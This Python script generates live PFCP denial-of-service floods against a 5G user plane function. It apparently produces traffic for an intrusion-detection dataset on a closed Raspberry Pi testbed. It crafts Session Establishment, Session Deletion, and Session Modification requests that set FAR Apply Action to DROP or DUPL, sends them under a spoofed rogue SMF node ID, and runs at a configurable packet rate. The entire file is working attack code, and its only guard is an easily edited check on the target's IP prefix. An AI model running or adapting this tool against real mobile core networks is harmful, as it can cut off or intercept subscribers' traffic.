#!/usr/bin/env python3
"""
pfcp_attack.py  --  live PFCP DoS generator, all four attack types.

Runs on pi-traffic. Builds BRAND-NEW PFCP control packets from scratch and
floods them at pi-sensor (the UPF) over the N4 cable. Nothing here is replayed:
every packet is crafted live, with new source port, sequence numbers and timing.

Four attacks, matching the dataset's four classes:
  establishment  -- Session Establishment Request flood (msg type 50)
  deletion       -- Session Deletion Request flood      (msg type 54)
  mod-drop       -- Session Modification Request flood, Apply Action = DROP (0x01)
  mod-dupl       -- Session Modification Request flood, Apply Action = DUPL (0x12)

The DROP / DUPL Apply Action bytes are exactly the ones found in the real
capture during PFCP dissection (step 12): DROP = 0x01, DUPL = 0x12 (FORW+DUPL).

Closed testbed only: refuses any target outside the private 192.168.50.0/24
cable between the two Pis. Stop any time with Ctrl+C.

    sudo python3 pfcp_attack.py --attack establishment --rate 400 --seconds 60
    sudo python3 pfcp_attack.py --attack deletion      --rate 400 --seconds 60
    sudo python3 pfcp_attack.py --attack mod-drop       --rate 400 --seconds 60
    sudo python3 pfcp_attack.py --attack mod-dupl       --rate 400 --seconds 60
"""
import argparse
import random
import socket
import struct
import time

PFCP_PORT = 8805
MSG = {
    "establishment": 50,
    "deletion": 54,
    "mod-drop": 52,
    "mod-dupl": 52,
}


def ie(ie_type, value):
    """One PFCP Information Element: type(2) + length(2) + value."""
    return struct.pack("!HH", ie_type, len(value)) + value


def node_id_ipv4(ip):
    return ie(60, b"\x00" + socket.inet_aton(ip))            # 0x00 = IPv4 node id


def f_seid(seid, ip):
    return ie(57, b"\x02" + struct.pack("!Q", seid) + socket.inet_aton(ip))


def create_pdr():
    return ie(1, ie(56, struct.pack("!H", 1)))               # Create PDR -> PDR ID


def create_far(apply_action):
    far_id = ie(108, struct.pack("!I", 1))
    aa = ie(44, bytes([apply_action]))                       # Apply Action IE
    return ie(3, far_id + aa)                                # Create FAR (grouped)


def update_far(apply_action):
    far_id = ie(108, struct.pack("!I", 1))
    aa = ie(44, bytes([apply_action]))
    return ie(10, far_id + aa)                               # Update FAR (grouped)


def build(attack, seq, src_ip):
    """Return the full PFCP payload bytes for the chosen attack."""
    msg_type = MSG[attack]

    if attack == "establishment":
        seid = 0
        body = (node_id_ipv4(src_ip) + f_seid(random.getrandbits(32), src_ip)
                + create_pdr() + create_far(0x02))           # FORW
    elif attack == "deletion":
        seid = random.getrandbits(32)                        # targets an existing session
        body = b""                                           # deletion request needs no IEs
    elif attack == "mod-drop":
        seid = random.getrandbits(32)
        body = update_far(0x01)                              # DROP
    elif attack == "mod-dupl":
        seid = random.getrandbits(32)
        body = update_far(0x12)                              # FORW+DUPL
    else:
        raise ValueError(attack)

    flags = 0x21                                             # v1, S flag -> SEID present
    tail = struct.pack("!Q", seid) + struct.pack("!I", seq)[1:] + b"\x00"
    length = len(tail) + len(body)
    header = struct.pack("!BBH", flags, msg_type, length)
    return header + tail + body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--attack", required=True, choices=list(MSG),
                    help="which PFCP attack to generate")
    ap.add_argument("--target", default="192.168.50.2", help="UPF IP (the cabled peer)")
    ap.add_argument("--rate", type=int, default=400, help="packets per second")
    ap.add_argument("--seconds", type=int, default=60, help="how long to run")
    ap.add_argument("--src", default="10.9.9.9", help="rogue SMF IP in the Node ID")
    a = ap.parse_args()

    if not a.target.startswith("192.168.50."):
        raise SystemExit("Refusing: target must be on the private 192.168.50.0/24 "
                         "cable between the two Pis.")

    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind(("", PFCP_PORT))
    interval = 1.0 / a.rate

    names = {"establishment": "Session Establishment Request",
             "deletion": "Session Deletion Request",
             "mod-drop": "Session Modification Request (Apply Action DROP)",
             "mod-dupl": "Session Modification Request (Apply Action DUPL)"}
    print(f"[attack] {a.attack}: {names[a.attack]} flood -> {a.target}:{PFCP_PORT}")
    print(f"[attack] {a.rate} pkt/s for {a.seconds}s")
    print("[attack] Ctrl+C to stop\n")

    sent, seq, t_end, next_t = 0, 1, time.time() + a.seconds, time.time()
    try:
        while time.time() < t_end:
            s.sendto(build(a.attack, seq, a.src), (a.target, PFCP_PORT))
            sent += 1
            seq = (seq + 1) & 0xFFFFFF
            if sent % a.rate == 0:
                print(f"  sent {sent} ({sent // a.rate}s)")
            next_t += interval
            sl = next_t - time.time()
            if sl > 0:
                time.sleep(sl)
    except KeyboardInterrupt:
        print("\n[attack] stopped by user")
    finally:
        s.close()
        print(f"[attack] done -- {sent} packets sent")


if __name__ == "__main__":
    main()
